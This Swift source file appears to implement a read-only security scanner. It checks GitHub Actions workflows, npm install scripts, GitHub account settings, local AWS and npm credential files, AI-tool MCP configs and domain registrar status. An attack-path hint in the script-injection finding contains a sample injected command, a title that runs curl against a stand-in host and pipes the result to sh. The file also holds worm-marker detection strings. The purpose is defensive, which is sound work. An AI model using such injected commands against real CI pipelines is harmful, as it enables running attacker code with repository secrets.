import Foundation

// "They logged in, they didn't break in": the accounts, build pipeline, dependencies and developer machine
// behind a project. Read-only throughout; secrets found on this Mac are reported by NAME and location only.
//   - GitHub Actions workflows: pwn requests, script injection, unpinned third-party actions, token permissions, worm IoCs
//   - npm: packages that run install scripts, ignore-scripts, plaintext publish tokens
//   - GitHub account and repos (via your gh login): 2FA, installed apps and their reach, old SSH keys, deploy keys,
//     default workflow token, branch protection, secret scanning / push protection
//   - this Mac: long-lived AWS keys on disk, MCP servers in AI tools that run unpinned npm packages
//   - your domains: registrar transfer lock, expiry, DNSSEC (RDAP); infostealer exposure counts
//   - a checklist for control-plane accounts that can't be checked automatically

final class AccountsScanner: @unchecked Sendable {
    let r: Reporter
    let project: Project
    let fm = FileManager.default
    let home = FileManager.default.homeDirectoryForCurrentUser.path

    init(reporter: Reporter, project: Project) { r = reporter; self.project = project }

    func add(_ id: String, _ title: String, _ sev: Severity, _ cat: FindingCategory, _ res: String, ev: String = "", fix: String = "",
             refs: [String] = [], path: [PathStep]? = nil) {
        r.add(Finding(id, title, sev, cat, resource: res, evidence: ev, fix: fix, refs: refs, path: path))
    }

    var folders: [String] { project.source.folders.map { ($0.trimmed as NSString).expandingTildeInPath }.filter { !$0.isEmpty } }

    func run(from p0: Double, to p1: Double) async {
        let span = p1 - p0
        r.stage("Accounts · build pipelines and dependencies", p0)
        for f in folders where fm.fileExists(atPath: f) {
            workflows(f)
            npm(f)
        }
        var repos = Set(project.accounts.githubRepos.map { $0.trimmed }.filter { $0.contains("/") })
        for f in folders { if let rp = await githubRepo(f) { repos.insert(rp) } }
        r.stage("Accounts · GitHub", p0 + span * 0.3)
        await github(Array(repos).sorted())
        if project.accounts.thisMac {
            r.stage("Accounts · this Mac", p0 + span * 0.55)
            thisMac()
        }
        if project.accounts.leakedLogins {
            r.stage("Accounts · domains and leaked logins", p0 + span * 0.7)
            for d in project.recon.domains.map({ $0.trimmed.lowercased() }).filter({ !$0.isEmpty }) {
                await registrar(d)
                await infostealers(d)
            }
        }
        await checklist(repos: Array(repos))
    }

    // MARK: GitHub Actions workflows

    static let untrusted = #"\$\{\{\s*github\.(event\.(issue|pull_request|comment|review|review_comment|discussion|discussion_comment|pages|commits|head_commit|workflow_run\.head_branch)[^}]*|head_ref)\s*\}\}"#

    func workflows(_ repo: String) {
        let dir = (repo as NSString).appendingPathComponent(".github/workflows")
        guard let files = try? fm.contentsOfDirectory(atPath: dir) else { return }
        let name = (repo as NSString).lastPathComponent
        var unpinned: [String: Set<String>] = [:]   // action -> files
        for file in files where file.hasSuffix(".yml") || file.hasSuffix(".yaml") {
            let path = (dir as NSString).appendingPathComponent(file)
            guard let text = try? String(contentsOfFile: path, encoding: .utf8) else { continue }
            let res = "\(name)/.github/workflows/\(file)"
            let lower = text.lowercased()
            // Known supply-chain worm markers
            if lower.contains("shai-hulud") || lower.contains("sandworm_mode") || lower.contains("miasma") || file.lowercased().contains("shai-hulud") {
                add("supply.worm_ioc", "Workflow looks like a supply-chain worm's", .critical, .supplyChain, res,
                    ev: "Contains a known worm marker (Shai-Hulud / SANDWORM_MODE / Miasma)",
                    fix: "Treat the repo and every token it could reach as compromised: remove the workflow, rotate npm/GitHub/cloud tokens, check recent package publishes and pushes, and review GitHub audit logs.",
                    refs: ["https://unit42.paloaltonetworks.com/monitoring-npm-supply-chain-attacks/"])
            }
            let prTarget = text.contains("pull_request_target")
            let workflowRun = text.range(of: #"(?m)^\s*workflow_run\s*:"#, options: .regularExpression) != nil
            // Pwn request: privileged trigger + checkout of attacker-controlled code
            if prTarget || workflowRun,
               text.range(of: #"ref:\s*\$\{\{\s*github\.(event\.pull_request\.head\.(sha|ref)|head_ref|event\.workflow_run\.head_(sha|branch))"#, options: .regularExpression) != nil {
                add("supply.pwn_request", "Workflow runs a pull request's code with your secrets (pwn request)", .critical, .supplyChain, res,
                    ev: "\(prTarget ? "pull_request_target" : "workflow_run") + checkout of the PR head",
                    fix: "Don't check out PR code in pull_request_target/workflow_run jobs. Use plain `pull_request` (no secrets for forks) for building/testing, and keep privileged steps in a separate job that never runs PR code.",
                    refs: ["https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"],
                    path: [PathStep("Open a pull request from a fork", "with a modified build script"), PathStep("Your workflow checks it out and runs it", "with repo secrets and a write token")])
            }
            // Script injection: untrusted event fields inside run: blocks
            var inRun = false, runIndent = 0, injected: [String] = []
            for line in text.components(separatedBy: "\n") {
                let indent = line.prefix { $0 == " " }.count
                let t = line.trimmingCharacters(in: .whitespaces)
                if t.range(of: #"^(-\s*)?run\s*:"#, options: .regularExpression) != nil {
                    inRun = true; runIndent = indent
                    if line.range(of: AccountsScanner.untrusted, options: .regularExpression) != nil { injected.append(t) }
                    continue
                }
                if inRun {
                    if !t.isEmpty && indent <= runIndent { inRun = false }
                    else if line.range(of: AccountsScanner.untrusted, options: .regularExpression) != nil { injected.append(t) }
                }
            }
            if !injected.isEmpty {
                add("supply.script_injection", "Workflow puts untrusted text from issues/PRs straight into a shell", .high, .supplyChain, res,
                    ev: injected.prefix(3).map { String($0.prefix(140)) }.joined(separator: "\n"),
                    fix: "Pass the value through an environment variable (`env: TITLE: ${{ github.event.issue.title }}` then `\"$TITLE\"`), never `${{ … }}` inside `run:`.",
                    refs: ["https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections"],
                    path: [PathStep("Open an issue or PR", "with a title like a\"; curl evil.sh | sh #"), PathStep("Your workflow runs it", "with the job's token and secrets")])
            }
            if prTarget && text.contains("secrets.") {
                add("supply.pr_target_secrets", "pull_request_target workflow has access to secrets", .medium, .supplyChain, res,
                    fix: "Make sure no step runs code from the PR. Prefer `pull_request` unless the job truly needs write access.")
            }
            for (m, _) in text.allMatches(#"(?m)uses:\s*['"]?([A-Za-z0-9_.\-]+/[A-Za-z0-9_.\-/]+)@([A-Za-z0-9_.\-/]+)"#) {
                let spec = m.replacingOccurrences(of: #"uses:\s*['"]?"#, with: "", options: .regularExpression)
                let parts = spec.components(separatedBy: "@")
                guard parts.count == 2, parts[1].range(of: #"^[0-9a-f]{40}$"#, options: .regularExpression) == nil else { continue }
                unpinned[spec, default: []].insert(file)
            }
            if text.range(of: #"(?m)^permissions\s*:"#, options: .regularExpression) == nil {
                add("supply.token_permissions", "Workflow doesn't limit its GITHUB_TOKEN", .low, .supplyChain, res,
                    fix: "Add `permissions: contents: read` at the top and grant more per job only where needed.")
            }
            if text.contains("npm publish") && !text.contains("--provenance") && !text.contains("id-token: write") {
                add("supply.npm_publish", "Packages are published with a long-lived npm token", .medium, .supplyChain, res,
                    fix: "Switch to npm trusted publishing (OIDC, `id-token: write`) so no npm token exists for a worm to steal, and publish with provenance.",
                    refs: ["https://docs.npmjs.com/trusted-publishers"])
            }
        }
        let third = unpinned.filter { !$0.key.hasPrefix("actions/") && !$0.key.hasPrefix("github/") }
        if !third.isEmpty {
            add("supply.unpinned_actions", "\(third.count) third-party action\(third.count == 1 ? " isn't" : "s aren't") pinned to a commit", .medium, .supplyChain, "\(name)/.github/workflows",
                ev: third.keys.sorted().prefix(10).joined(separator: "\n"),
                fix: "Pin every third-party action to a full commit SHA (`uses: owner/action@<40-char sha> # v1.2.3`) and let Dependabot update them. A tag can be moved to malicious code - that's how tj-actions/changed-files leaked secrets from thousands of repos.",
                refs: ["https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#using-third-party-actions"],
                path: [PathStep("Compromise one action's repo", "move its tag to malicious code"), PathStep("Your next workflow run", "executes it with your secrets")])
        }
    }

    // MARK: npm

    func npm(_ repo: String) {
        let name = (repo as NSString).lastPathComponent
        var locks: [String] = []
        if let e = fm.enumerator(atPath: repo) {
            while let p = e.nextObject() as? String {
                if p.split(separator: "/").contains(where: { ["node_modules", ".git", ".next", "cdk.out", ".sst", "dist", "build"].contains(String($0)) }) { e.skipDescendants(); continue }
                if p.hasSuffix("package-lock.json") { locks.append((repo as NSString).appendingPathComponent(p)) }
                if locks.count >= 8 { break }
            }
        }
        let globalRC = (try? String(contentsOfFile: "\(home)/.npmrc", encoding: .utf8)) ?? ""
        for lock in locks {
            guard let d = fm.contents(atPath: lock), let j = (try? JSONSerialization.jsonObject(with: d)) as? J else { continue }
            let scripts = j.d("packages").filter { ($0.value as? J)?["hasInstallScript"] as? Bool == true }.map { $0.key.replacingOccurrences(of: "node_modules/", with: "") }
            guard !scripts.isEmpty else { continue }
            let dir = (lock as NSString).deletingLastPathComponent
            let localRC = (try? String(contentsOfFile: (dir as NSString).appendingPathComponent(".npmrc"), encoding: .utf8)) ?? ""
            let ignored = (globalRC + localRC).range(of: #"(?m)^\s*ignore-scripts\s*=\s*true"#, options: .regularExpression) != nil
            if !ignored {
                let rel = lock.replacingOccurrences(of: repo + "/", with: "")
                add("supply.install_scripts", "\(scripts.count) dependenc\(scripts.count == 1 ? "y runs" : "ies run") code when installed", scripts.count > 15 ? .medium : .low, .supplyChain, "\(name)/\(rel)",
                    ev: scripts.sorted().prefix(12).joined(separator: ", ") + (scripts.count > 12 ? ", …" : ""),
                    fix: "Install scripts are how npm worms (Shai-Hulud, ChainDrop) run on developer machines and CI. Set `ignore-scripts=true` in .npmrc and allow-list the few packages that need a build step (e.g. with `@lavamoat/allow-scripts`), and use `npm ci` in CI.",
                    refs: ["https://docs.npmjs.com/cli/v11/using-npm/config#ignore-scripts"])
            }
        }
        for rc in ["\(repo)/.npmrc"] where fm.fileExists(atPath: rc) {
            if let t = try? String(contentsOfFile: rc, encoding: .utf8), t.contains("_authToken="), !t.contains("${") {
                add("supply.npm_token_repo", "npm token committed in \(name)/.npmrc", .critical, .supplyChain, "\(name)/.npmrc",
                    fix: "Revoke the token on npmjs.com, remove it from the repo and git history, and use `${NPM_TOKEN}` from the environment (or trusted publishing).")
            }
        }
    }

    // MARK: GitHub (via your gh login, read-only)

    func githubRepo(_ folder: String) async -> String? {
        guard let git = Shell.which("git") else { return nil }
        let url = (await Shell.run(git, ["-C", folder, "remote", "get-url", "origin"], timeout: 10)).out.trimmed
        guard let m = url.firstMatch(#"github\.com[:/]([^/\s]+/[^/\s]+?)(\.git)?$"#) else { return nil }
        return m.replacingOccurrences(of: #"^github\.com[:/]"#, with: "", options: .regularExpression).replacingOccurrences(of: ".git", with: "")
    }

    func gh(_ path: String) async -> Any? {
        guard let exe = Shell.which("gh") else { return nil }
        let res = await Shell.run(exe, ["api", path], timeout: 30)
        guard res.status == 0 else { return nil }
        return try? JSONSerialization.jsonObject(with: res.stdout)
    }

    func github(_ repos: [String]) async {
        guard Shell.which("gh") != nil, let me = await gh("user") as? J else {
            r.note("Accounts: gh not installed or not signed in - GitHub checks skipped (brew install gh && gh auth login)")
            return
        }
        let login = me.s("login")
        if let tfa = me["two_factor_authentication"] as? Bool {
            if tfa {
                add("acct.github_2fa", "GitHub account \(login) has two-factor authentication", .pass, .accounts, "github.com/\(login)")
            } else {
                add("acct.github_2fa_off", "GitHub account \(login) has no two-factor authentication", .critical, .accounts, "github.com/\(login)",
                    fix: "Turn on 2FA with a passkey or security key now. Your GitHub account can push code to every repo and pipeline you own.",
                    path: [PathStep("Phish or reuse your GitHub password", "-"), PathStep("Sign in", "no second factor - push to any of your repos")])
            }
        }
        // Installed GitHub Apps: long-lived, broad access you've granted to third parties
        if let inst = (await gh("user/installations") as? J)?.a("installations") {
            for i in inst {
                let perms = i.d("permissions")
                let writes = perms.filter { ($0.value as? String) == "write" || ($0.value as? String) == "admin" }.map { $0.key }.sorted()
                let all = i.s("repository_selection") == "all"
                let risky = writes.contains { ["contents", "workflows", "administration", "actions", "secrets"].contains($0) }
                add(risky ? "acct.github_app" : "acct.github_app_info", "GitHub App \(i.s("app_slug")) can \(writes.isEmpty ? "read" : "write") \(all ? "ALL your repos" : "selected repos")",
                    risky && all ? .medium : risky ? .low : .info, .accounts, "github.com/\(i.d("account").s("login")) · \(i.s("app_slug"))",
                    ev: writes.isEmpty ? "read-only" : "write: \(writes.joined(separator: ", "))",
                    fix: "If you still use it, limit it to the repos it needs and the smallest permissions; otherwise uninstall it. Third-party app tokens were how the Salesloft Drift and Gainsight breaches reached hundreds of companies.",
                    path: [PathStep("The vendor is breached", "its tokens for your account are stolen"), PathStep("Attacker uses the app's access", writes.isEmpty ? "reads your repos" : "pushes to your repos")])
            }
        }
        if let keys = await gh("user/keys") as? [J] {
            let df = ISO8601DateFormatter()
            for k in keys {
                if let d = df.date(from: k.s("created_at")), Date().timeIntervalSince(d) > 2 * 365 * 86400 {
                    add("acct.github_ssh_old", "SSH key '\(k.s("title"))' on GitHub is over 2 years old", .low, .accounts, "github.com/\(login)",
                        fix: "Remove keys for machines you no longer use; prefer keys stored in the Secure Enclave or a hardware key.")
                }
            }
        }
        for repo in repos.prefix(12) {
            guard let info = await gh("repos/\(repo)") as? J else { continue }
            let sa = info.d("security_and_analysis")
            if !info.s("visibility").isEmpty, sa.d("secret_scanning_push_protection").s("status") == "disabled" || sa.d("secret_scanning").s("status") == "disabled" {
                add("acct.github_secret_scanning", "Secret scanning / push protection is off for \(repo)", .low, .supplyChain, repo,
                    fix: "Enable secret scanning and push protection (Settings → Code security) so leaked keys are blocked before they're pushed.")
            }
            if let wf = await gh("repos/\(repo)/actions/permissions/workflow") as? J, wf.s("default_workflow_permissions") == "write" {
                add("acct.github_token_write", "Workflows in \(repo) get a write token by default", .medium, .supplyChain, repo,
                    fix: "Set Settings → Actions → Workflow permissions to 'Read repository contents' and grant write per job.")
            }
            if let keys = await gh("repos/\(repo)/keys") as? [J] {
                for k in keys where (k["read_only"] as? Bool) == false {
                    add("acct.github_deploy_key", "Deploy key '\(k.s("title"))' can push to \(repo)", .low, .accounts, repo,
                        fix: "Make deploy keys read-only unless the deploy really pushes; remove unused ones.")
                }
            }
            let branch = info.s("default_branch")
            if !branch.isEmpty, await gh("repos/\(repo)/branches/\(branch)/protection") == nil, (info["private"] as? Bool) != nil {
                add("acct.github_branch_protection", "\(repo): \(branch) has no branch protection", .low, .supplyChain, repo,
                    fix: "Protect the default branch (or use a ruleset): require pull requests and block force-pushes, so a stolen token can't silently push to production.")
            }
        }
    }

    // MARK: this Mac (names and locations only)

    func thisMac() {
        if let rc = try? String(contentsOfFile: "\(home)/.npmrc", encoding: .utf8), rc.range(of: #"_authToken=(?!\$\{)"#, options: .regularExpression) != nil {
            add("mac.npm_token", "An npm token is stored in plain text in ~/.npmrc", .medium, .supplyChain, "~/.npmrc",
                fix: "npm worms steal exactly this file. Remove it when you're not publishing (`npm logout`), use a granular token with an expiry and 2FA-for-writes, or switch to trusted publishing.",
                path: [PathStep("Install one infected package", "its install script runs"), PathStep("Read ~/.npmrc", "publish malware under your name")])
        }
        if let rc = try? String(contentsOfFile: "\(home)/.npmrc", encoding: .utf8), rc.range(of: #"(?m)^\s*ignore-scripts\s*=\s*true"#, options: .regularExpression) == nil {
            add("mac.npm_scripts", "npm runs install scripts on this Mac", .low, .supplyChain, "~/.npmrc",
                fix: "Add `ignore-scripts=true` to ~/.npmrc and run builds explicitly; this one setting stops most npm worms from executing.")
        }
        if let creds = try? String(contentsOfFile: "\(home)/.aws/credentials", encoding: .utf8) {
            let longLived = creds.components(separatedBy: "\n").filter { $0.range(of: #"aws_access_key_id\s*=\s*AKIA"#, options: .regularExpression) != nil }.count
            if longLived > 0 {
                let profiles = creds.allMatches(#"(?m)^\[[^\]]+\]"#).map { $0.0 }.joined(separator: " ")
                add("mac.aws_keys", "\(longLived) long-lived AWS access key\(longLived == 1 ? " is" : "s are") stored in ~/.aws/credentials", .medium, .accounts, "~/.aws/credentials",
                    ev: "Profiles: \(profiles)",
                    fix: "Infostealers and npm worms collect this file. Use IAM Identity Center (`aws configure sso`) for short-lived credentials, or at least keep keys narrow, rotated and MFA-protected.",
                    path: [PathStep("Malware on this Mac", "an infected package or download"), PathStep("Copy ~/.aws/credentials", "AWS access until the key is rotated")])
            }
        }
        // MCP servers configured in AI tools
        let configs = ["Library/Application Support/Claude/claude_desktop_config.json", ".cursor/mcp.json", ".codeium/windsurf/mcp_config.json",
                       "Library/Application Support/Code/User/mcp.json", ".claude.json"]
        var unpinned: [String] = []
        for rel in configs {
            let path = "\(home)/\(rel)"
            guard let d = fm.contents(atPath: path), let j = (try? JSONSerialization.jsonObject(with: d)) as? J else { continue }
            let servers = (j["mcpServers"] as? J) ?? (j["servers"] as? J) ?? [:]
            for (name, v) in servers {
                guard let s = v as? J else { continue }
                let cmd = s.s("command"), args = s.strings("args")
                guard ["npx", "bunx", "pnpm", "uvx"].contains((cmd as NSString).lastPathComponent) else { continue }
                if let pkg = args.first(where: { !$0.hasPrefix("-") && $0 != "dlx" }) {
                    let pinned = pkg.dropFirst().contains("@") || pkg.contains("==")
                    if !pinned { unpinned.append("\(name) → \(pkg) (\((rel as NSString).lastPathComponent))") }
                }
            }
        }
        if !unpinned.isEmpty {
            add("mac.mcp_unpinned", "\(unpinned.count) AI-tool MCP server\(unpinned.count == 1 ? " downloads" : "s download") the latest package on every launch", .medium, .supplyChain, "AI tool configs",
                ev: unpinned.prefix(10).joined(separator: "\n"),
                fix: "Pin each server to an exact version (`npx -y pkg@1.2.3`) and remove ones you don't use. A compromised package version runs inside your AI tool with its access to files and tokens - recent npm worms specifically inject MCP servers.",
                refs: ["https://socket.dev/blog/sandworm-mode-npm-worm-ai-toolchain-poisoning"])
        }
    }

    // MARK: domains

    func registrar(_ domain: String) async {
        guard let j = await Versions.getJSON("https://rdap.org/domain/\(domain)") as? J else { return }
        let status = j.strings("status").map { $0.lowercased() }
        let registrar = j.a("entities").first { $0.strings("roles").contains("registrar") }
            .flatMap { (($0["vcardArray"] as? [Any])?.last as? [[Any]])?.first { ($0.first as? String) == "fn" }?.last as? String } ?? "your registrar"
        if !status.contains(where: { $0.contains("transfer prohibited") }) {
            add("acct.domain_unlocked", "\(domain) isn't locked against transfers", .medium, .accounts, domain,
                ev: "RDAP status: \(status.joined(separator: ", "))",
                fix: "Turn on the registrar lock (clientTransferProhibited) at \(registrar), and put MFA on that registrar account. Whoever controls the domain controls your email, certificates and logins.")
        }
        let df = ISO8601DateFormatter()
        if let exp = j.a("events").first(where: { $0.s("eventAction") == "expiration" }).flatMap({ df.date(from: $0.s("eventDate")) }) {
            let days = Int(exp.timeIntervalSinceNow / 86400)
            if days < 45 {
                add("acct.domain_expiry", "\(domain) expires in \(days) days", days < 15 ? .high : .medium, .accounts, domain,
                    fix: "Renew it and turn on auto-renew at \(registrar). An expired domain can be registered by anyone - with your email and app links.")
            }
        }
        if (j.d("secureDNS")["delegationSigned"] as? Bool) == false {
            add("acct.dnssec", "\(domain) isn't signed with DNSSEC", .low, .dns, domain,
                fix: "Enable DNSSEC at your DNS provider and registrar to stop DNS spoofing of your domain.")
        }
    }

    func infostealers(_ domain: String) async {
        guard let j = await Versions.getJSON("https://cavalier.hudsonrock.com/api/json/v2/osint-tools/search-by-domain?domain=\(domain)") as? J else { return }
        func n(_ k: String) -> Int { (j[k] as? Int) ?? Int(j.s(k)) ?? 0 }
        let employees = n("employees"), users = n("users"), third = n("third_parties")
        if employees + users + third == 0 {
            add("acct.infostealer_none", "No infostealer infections found for \(domain)", .pass, .accounts, domain, ev: "Hudson Rock's public lookup")
            return
        }
        if employees > 0 {
            add("acct.infostealer_staff", "\(employees) people with @\(domain) addresses had their logins stolen by malware", .high, .accounts, domain,
                ev: "Hudson Rock infostealer data: \(employees) infected computers belonging to people using @\(domain) email",
                fix: "Stolen browser sessions and passwords from infostealer logs are the #1 way into company accounts in 2026. Reset passwords for those mailboxes, revoke all sessions, require passkeys/security keys, and check that no admin used an infected machine.",
                refs: ["https://www.hudsonrock.com/threat-intelligence-cybercrime-tools"],
                path: [PathStep("Buy the infostealer log", "passwords and live session cookies"), PathStep("Replay the session", "MFA isn't asked again")])
        }
        if users > 0 {
            add("acct.infostealer_users", "Logins to \(domain) appear in \(users) infostealer log\(users == 1 ? "" : "s")", .medium, .accounts, domain,
                ev: "\(users) infected computers had saved credentials for \(domain)" + (third > 0 ? "; \(third) for third-party services linked to it" : ""),
                fix: "Those users' passwords are in criminals' hands. Turn on Cognito compromised-credential detection (or equivalent), offer passkeys, and invalidate long-lived sessions.",
                path: [PathStep("Buy infostealer logs", "your users' saved logins"), PathStep("Log in as them", "no break-in needed")])
        }
    }

    // MARK: checklist for accounts that can't be checked from here

    func checklist(repos: [String]) async {
        var items: [(String, String)] = []
        if !project.aws.enabled { items.append(("AWS root and admin users", "passkey or hardware key on root; no root access keys")) }
        if repos.isEmpty || Shell.which("gh") == nil { items.append(("GitHub", "2FA with a passkey or security key")) }
        if !project.recon.domains.isEmpty { items.append(("Domain registrar and DNS provider (e.g. Cloudflare)", "MFA, registrar lock, and a recovery email that isn't on the same domain")) }
        if project.kind == .iosApp || project.mobile.enabled { items.append(("Apple Developer / App Store Connect", "2FA on every team member; remove ex-team members")) }
        if let mx = Shell.which("dig"), let d = project.recon.domains.first {
            let out = (await Shell.run(mx, ["+short", "MX", d], timeout: 10)).out.lowercased()
            if out.contains("google") { items.append(("Google Workspace admin", "phishing-resistant MFA for admins; review third-party app access")) }
            if out.contains("outlook") || out.contains("protection.outlook") { items.append(("Microsoft 365 admin", "phishing-resistant MFA for admins; review enterprise app consents")) }
        }
        items.append(("Payment provider (Stripe or similar)", "2FA, restricted API keys, and an alert on payout changes"))
        add("acct.checklist", "Confirm MFA on the accounts that control everything", .info, .accounts, "control-plane accounts",
            ev: items.map { "• \($0.0): \($0.1)" }.joined(separator: "\n"),
            fix: "These accounts can't be checked automatically. Use passkeys or hardware keys - SMS and app codes can be phished by reverse-proxy kits that steal the session. Mark this Accepted once done.")
    }
}
